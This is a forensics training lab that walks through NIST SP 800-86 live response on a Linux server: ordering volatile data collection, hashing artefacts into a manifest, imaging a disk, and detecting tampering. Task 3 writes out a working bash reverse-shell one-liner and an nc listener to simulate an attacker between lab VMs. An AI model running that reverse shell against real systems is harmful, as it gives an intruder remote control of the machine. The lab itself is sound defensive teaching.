# Lab 05-05 — NIST SP 800-86 Live Response: Collection Order, Volatile Data, Integrity and Preservation

| Item | Value |
|---|---|
| Lab ID | `ccnacbr-lab-05-05-volatile-evidence-collection-and-integrity` |
| Track / Module | Security — CCNA Cybersecurity — [05 Security Policies and Procedures](../../README.md) |
| Level | 1 Fundamentals |
| Difficulty | Intermediate |
| Estimated time | 150 minutes |
| Platforms | Ubuntu VMs on VirtualBox, VMware Workstation, Hyper-V, GNS3 or CML |
| Requirements | Ubuntu Server 24.04 with a second small disk, Python 3, optional AVML — all free |
| Exam mapping | CCNA Cybersecurity 200-201 v1.2 — 5.6.a, 5.6.b, 5.6.c, 5.6.d |
| Validation status | Static review — `collect_volatile.sh` was smoke-run on a Linux container and `verify_manifest.py` was run on the bundled synthetic case (section 10); the VM, AVML and disk-imaging steps were not executed |

## 1. Objective

- Explain the four NIST SP 800-86 forensic phases (collection, examination, analysis, reporting) and where live response fits.
- Collect volatile data from a running Linux server in a justified order of volatility, without writing to the suspect disk.
- Protect **data integrity** with per-artefact SHA-256 hashes and a hashed manifest.
- **Preserve** the evidence: read-only copies, a working copy for analysis, a disk image verified against its source.
- Prove that the controls work by detecting tampering, extra files and out-of-order collection.

## 2. Scenario

At 10:14 UTC the SOC sees an outbound connection from the public web server `web01` to
203.0.113.66:4444 — a classic reverse-shell port. Shutting the server down would destroy the
connection table, the process tree and memory; leaving it up lets the attacker continue. The IR
lead decides: *collect volatile data first (5 minutes), then isolate*. You are the responder with
the jump kit (a USB stick with the collection script). A synthetic example of the result is in
[`data/sample-case/`](data/sample-case/).

## 3. Required Devices

| Device | Role | Suggested image | Licence | Qty |
|---|---|---|---|---|
| WEB01 | Live system | Ubuntu Server 24.04 + nginx, a second 64 MB virtual disk `/dev/sdb` | Free | 1 |
| SOC01 | Analyst / verifier | Ubuntu 24.04 desktop with Python 3 | Free | 1 |
| EVIDENCE | External volume | Virtual USB disk attached to WEB01 (or NFS export on SOC01) | — | 1 |
| LAB-NET | Isolated segment | Hypervisor internal network | — | 1 |

## 4. Topology

```mermaid
flowchart LR
    WEB01["WEB01 live system<br/>172.20.99.21<br/>/dev/sdb small data disk"] --- N(("LAB-NET<br/>172.20.99.0/24"))
    SOC01["SOC01 analyst<br/>172.20.99.10<br/>verify_manifest.py"] --- N
    USB[("EVIDENCE volume<br/>/mnt/evidence")] -.->|attached to| WEB01
```

## 5. IP Addressing Table

| Device | Interface | IPv4 | Description |
|---|---|---|---|
| WEB01 | ens3 | 172.20.99.21/24 | Live system |
| SOC01 | ens3 | 172.20.99.10/24 | Analyst |
| (synthetic case) web01 | ens3 | 172.20.20.21 | Address seen in `data/sample-case` |

## 6. VLAN Table

Not applicable — one isolated segment.

## 7. Configuration Files

| File | Purpose |
|---|---|
| [scripts/collect_volatile.sh](scripts/collect_volatile.sh) | Live-response collector: order of volatility, UTC start/end, SHA-256, read-only, hashed manifest |
| [scripts/verify_manifest.py](scripts/verify_manifest.py) | Verifier for integrity, preservation and order |
| [data/sample-case/web01-20261228T101500Z/](data/sample-case/web01-20261228T101500Z/manifest.csv) | Synthetic seven-artefact collection with manifest |

## 8. Implementation Steps

**Task 1 — Decide the order (5.6.a).** Read the collector. It follows this order and you must be able to justify it:

| # | Artefact | Why at this position |
|---|---|---|
| 1 | System time | Takes milliseconds; every later timestamp is interpreted against it (clock skew is recorded, not corrected) |
| 2 | Memory (optional AVML) | The most volatile store, and every command you run afterwards changes it |
| 3 | Network connections, ARP cache, routes | Change within seconds; show the live attacker session |
| 4 | Logged-in users | Sessions end when the attacker notices |
| 5 | Processes, open files, `/proc/*/exe` | Processes exit; a deleted binary survives only as `/proc/<pid>/exe` |
| 6 | Network configuration, modules, mounts | Change rarely, but are lost at reboot |
| 7 | Scheduled tasks, recent log-ins | On disk, least volatile of the live set |

Compare it with the suggested order in SP 800-86 (network connections, login sessions, memory, processes,
open files, network configuration, OS time) and with RFC 3227. Write one sentence on why the lab records the
time first and when you would put memory first.

**Task 2 — Prepare the external volume.** Attach a second virtual disk as the evidence volume to WEB01,
then:

```bash
sudo mkfs.ext4 -L EVIDENCE /dev/sdc && sudo mkdir -p /mnt/evidence && sudo mount /dev/sdc /mnt/evidence
sudo cp scripts/collect_volatile.sh /mnt/evidence/   # the tool runs from the jump kit, not the suspect disk
```

**Task 3 — Simulate the suspicious connection (lab only).** On SOC01 start a listener `nc -lvnp 4444`; on
WEB01 run `sudo -u www-data bash -c 'sh -i >& /dev/tcp/172.20.99.10/4444 0>&1' &`. This is a harmless shell
between two lab VMs you own; close it after Task 4.

**Task 4 — Collect volatile data (5.6.d).**

```bash
sudo bash /mnt/evidence/collect_volatile.sh /mnt/evidence/CASE-2026-014
# with memory: sudo bash /mnt/evidence/collect_volatile.sh /mnt/evidence/CASE-2026-014 --memory /mnt/evidence/avml
```

Write the manifest hash printed at the end on the custody form (time, collector, device, hash).
Find the reverse shell in `02-network-connections.txt` and its parent in `06-processes.txt` (nginx worker → `sh`).

**Task 5 — Image a disk and verify integrity (5.6.b).**

```bash
sudo sha256sum /dev/sdb | tee /mnt/evidence/CASE-2026-014/sdb.source.sha256
sudo dd if=/dev/sdb of=/mnt/evidence/CASE-2026-014/sdb.img bs=4M conv=noerror,sync status=progress
sha256sum /mnt/evidence/CASE-2026-014/sdb.img       # must equal the source hash
```

(`dc3dd` or `dcfldd` hash while copying in one pass; `conv=noerror,sync` pads unreadable blocks with zeros
— note that this would change the hash of a failing disk, so record any read errors.)

**Task 6 — Preserve (5.6.c).** Make the case read-only and analyse only a working copy:

```bash
sudo chmod 0444 /mnt/evidence/CASE-2026-014/*/* /mnt/evidence/CASE-2026-014/sdb.img
cp -r /mnt/evidence/CASE-2026-014 ~/work-copy           # analysis happens here
sudo mount -o ro,loop,noexec,noload ~/work-copy/sdb.img /mnt/img   # noload: do not replay the ext4 journal
sudo umount /dev/sdc                                   # then store the volume (sealed bag, custody form)
```

**Task 7 — Verify the bundled sample case.** On SOC01, copy the sample case (git does not keep read-only
permissions, so the first run reports `PRESERVE` problems), apply read-only permissions and verify again:

```bash
cp -r data/sample-case/web01-20261228T101500Z /tmp/case && python3 scripts/verify_manifest.py /tmp/case
chmod 0444 /tmp/case/0* && python3 scripts/verify_manifest.py /tmp/case
```

**Task 8 — Prove tamper detection.** Edit one artefact (change `4444` to `443` in `02-network-connections.txt`
after `chmod u+w`), add a file `notes.txt` to the case folder and run the verifier again. Then verify your
own WEB01 collection on SOC01.

## 9. Verification

| Check | Evidence | Proves |
|---|---|---|
| Order | Written justification table + manifest sequence | 5.6.a |
| Integrity | Image hash equals source hash; verifier `sha256 OK` for every artefact | 5.6.b |
| Preservation | Mode `0o444`, working copy used, image mounted `ro,noload` | 5.6.c |
| Volatile data | Reverse shell visible in connections, processes and open files | 5.6.d |
| Controls work | Tampered file reported `BAD`, `notes.txt` reported as unlisted | 5.6.b–c |

## 10. Expected Output

Actual verifier output on the sample case after `chmod 0444` (Task 7):

```text
   1 system-time          sha256 OK   mode 0o444  2026-12-28T10:15:00.104Z
   2 network-connections  sha256 OK   mode 0o444  2026-12-28T10:15:00.140Z
   3 arp-neighbour-cache  sha256 OK   mode 0o444  2026-12-28T10:15:00.195Z
   4 routing-table        sha256 OK   mode 0o444  2026-12-28T10:15:00.208Z
   5 logged-in-users      sha256 OK   mode 0o444  2026-12-28T10:15:00.222Z
   6 processes            sha256 OK   mode 0o444  2026-12-28T10:15:00.268Z
   7 open-files           sha256 OK   mode 0o444  2026-12-28T10:15:00.338Z
all checks passed
```

Actual output after the tampering in Task 8:

```text
   2 network-connections  sha256 BAD  mode 0o444  2026-12-28T10:15:00.140Z
   ...
INTEGRITY 02-network-connections.txt hash differs from manifest (altered after collection)
PRESERVE  unlisted file in case folder: notes.txt
```

Volatile evidence in the sample case (synthetic):

```text
tcp   ESTAB  0      0       172.20.20.21:41870  203.0.113.66:4444   users:(("sh",pid=5120,fd=3))
   5120     813 www-data Mon Dec 28 09:58:41 2026        16:22 sh -c sh -i
```

Representative tail of a live collection on WEB01:

```text
[13] recent-logins -> 13-recent-logins.txt
collection complete: /mnt/evidence/CASE-2026-014/web01-20261228T101500Z (13 artefacts). Record the manifest hash on the custody form:
5c1f...e09a  manifest.csv
```

## 11. Troubleshooting Scenarios

**Fault A — out-of-order collection.** *Inject:* in a copy of the sample manifest swap the `seq` values of
`processes` and `routing-table` (and rename the two files to match), recompute `manifest.csv.sha256`.
*Symptom:* `ORDER routing-table collected after a less volatile artefact`. *Root cause:* the responder ran
commands ad hoc. *Fix:* use the scripted order; if a deviation was necessary, record why in the case notes.

**Fault B — image hash differs from source hash.** *Cause:* the source disk was mounted read-write during
imaging (journal replay, atime updates) or has bad sectors. *Fix:* image an unmounted device (or via a hardware
write blocker for physical media), hash both again, record read errors.

**Fault C — root can still modify `0444` files.** *Symptom:* tampering with `sudo` succeeds. *Root cause:*
permissions are not a control against root. *Fix:* hashes detect the change; for stronger preservation use
`chattr +i`, write-once storage, or store the manifest hash outside the case (custody form, ticket).

**Fault D — `ss` shows no process names.** The collector was run without `sudo`. Re-run as root and note the
second collection time in the case log.

## 12. Final Solution

A case folder on the external volume with a 13-artefact collection (14 with memory), a hashed manifest
recorded on the custody form, a verified disk image, read-only originals and a separate working copy. The
verifier reports `all checks passed` on the originals and detects every injected change.

## 13. Lessons Learned

- Collect from most to least volatile, but *write down* the order you used and why; consistency is what makes evidence defensible.
- Every command changes the live system; minimise them, script them, and run them from trusted media.
- A hash proves integrity only if it was recorded somewhere the attacker (or analyst) could not change.
- Preserve originals, analyse copies, and mount images read-only without journal replay.
- Live response is a containment decision: collect quickly, then isolate.

## 14. Cleanup and Reset

1. Close the lab shell: `kill %1` on WEB01 and stop `nc` on SOC01.
2. `sudo umount /mnt/img /mnt/evidence`; detach the evidence disk or delete it.
3. Delete `/tmp/case` and `~/work-copy`; revert WEB01 to its pre-lab checkpoint (the reverse-shell exercise leaves traces in logs).
